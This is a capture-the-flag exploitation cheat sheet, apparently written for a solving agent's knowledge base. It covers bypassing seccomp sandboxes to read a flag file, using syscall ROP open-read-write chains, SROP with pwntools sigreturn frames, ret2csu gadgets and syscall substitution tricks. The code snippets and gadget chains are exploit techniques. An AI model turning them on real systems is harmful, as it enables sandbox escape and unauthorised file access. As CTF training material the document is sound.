---
id: pwn/srop-seccomp
title: SROP, Syscall ROP & seccomp Bypass (ORW)
domain: pwn
tags: [pwn, srop, seccomp, orw, syscall, ret2csu, sigreturn, rop, sandbox]
triggers: [seccomp, syscall, orw, sandbox, open, read, write, sigreturn, rt_sigreturn, no system]
summary: Bypass seccomp filters and restricted libc calls using syscall ROP, ret2csu, and SROP to read the flag file.
---
# SROP, Syscall ROP & seccomp Bypass (ORW)

## 1. Confirm the Constraint
- Check seccomp: `seccomp-tools` may be absent; inspect binary (`objdump -d | rg seccomp`), run under `strace` to see allowed syscalls, or test `system("/bin/sh")` failure.
- If `execve`/`system` blocked, goal becomes **ORW**: `open("/flag", O_RDONLY)`, `read(fd, buf, n)`, `write(1, buf, n)` (or `openat`).
- Check for a `syscall` gadget: `ROP(elf).find_gadget(['syscall','ret'])`, `ROP(elf).syscall` in pwntools.
- Check `sigreturn` availability: if `rax` can be set to 15 and `syscall` executed, SROP is possible.

## 2. Standard Syscall ROP (no seccomp on syscalls)
```python
from pwn import *
context.binary = elf = ELF('./chall')
libc = ELF('./libc.so.6')
rop = ROP(elf)
# set rdi=/flag, rsi=0, rdx=0; call libc open/read/write if imported or syscall
```
- Find gadgets: `pop rdi; ret`, `pop rsi; ret`, `pop rdx; ret` (or `pop rdx; pop rbx; ret`), `pop rax; ret`, `syscall; ret`.
- If no `pop rdx` in binary, use libc gadget or `ret2csu` (x86_64 `__libc_csu_init` gadgets to set rdx/rsi/rdi and call a function pointer).
- Write `/flag` into `.bss` with `read(0, bss, 0x20)` or use an existing string.

Example ORW chain:
```text
pop rdi; ret        -> bss (path)
pop rsi; ret        -> 0
pop rdx; ret        -> 0
pop rax; ret        -> 2 (SYS_open)
syscall; ret
# read(fd=rax -> mov rdi, rax gadget or assume fd=3)
```
- Often `open` returns fd 3 in a fresh process; if not, use `mov rdi, rax; ...; syscall` gadget or use `openat(AT_FDCWD=-100, path, 0)`.
- Then `read(3, bss, 0x100)` and `write(1, bss, 0x100)`.

## 3. SROP (Sigreturn-Oriented Programming)
When only a `syscall; ret` gadget exists and you can control `rax=15` (e.g., `read` return value = 15 bytes):
```python
frame = SigreturnFrame()
frame.rax = 0          # SYS_read
frame.rdi = 0
frame.rsi = bss
frame.rdx = 0x400
frame.rip = syscall_ret
frame.rsp = bss
payload = flat({offset: [syscall_ret, 15, bytes(frame)]})
```
- Typical chain: call `read(0, bss, 0xf)` to set `rax=15`, then `syscall` triggers `rt_sigreturn`, restoring all registers from the fake frame.
- Use frame to invoke `execve("/bin/sh", 0, 0)` if allowed, else `open/read/write` frames.
- If `rax` control needed, use `pop rax; ret` or read return length trick.

## 4. ret2csu
When binary lacks pop rdx/rsi gadgets, `__libc_csu_init` provides:
```text
pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
mov rdx, r14; mov rsi, r13; mov edi, r12d; call [r15+rbx*8]
```
- Set `rbx=0`, `rbp=1`, `r12=edi`, `r13=rsi`, `r14=rdx`, `r15=GOT entry` of `read`/`open`, then call `[r15]`.
- Add a stack pivot/call gadget after to continue chain.

## 5. Seccomp Filter Tricks
- If `open` blocked but `openat` allowed, use `openat(AT_FDCWD, "/flag", 0)`.
- If `execve` blocked but `execveat` allowed, use `execveat`.
- If path contains "flag" filtered, use `openat` with relative path or `readlink`/`getdents` to enumerate `/` and construct path in memory.
- `sendfile(1, fd, NULL, 100)` can replace read+write if both blocked.
- Check architecture-specific syscall numbers (x86_64: open=2, openat=257, read=0, write=1, sendfile=40).

## Pitfalls
- Verify syscall numbers for the target arch (x86_64 vs aarch64).
- Keep stack 16-byte aligned before `syscall`/libc calls.
- Test locally with the same seccomp filter; use `strace` to confirm `openat`/`read`/`write` succeed.
- Log the final ORW/SROP chain and flag output in `facts.jsonl`.
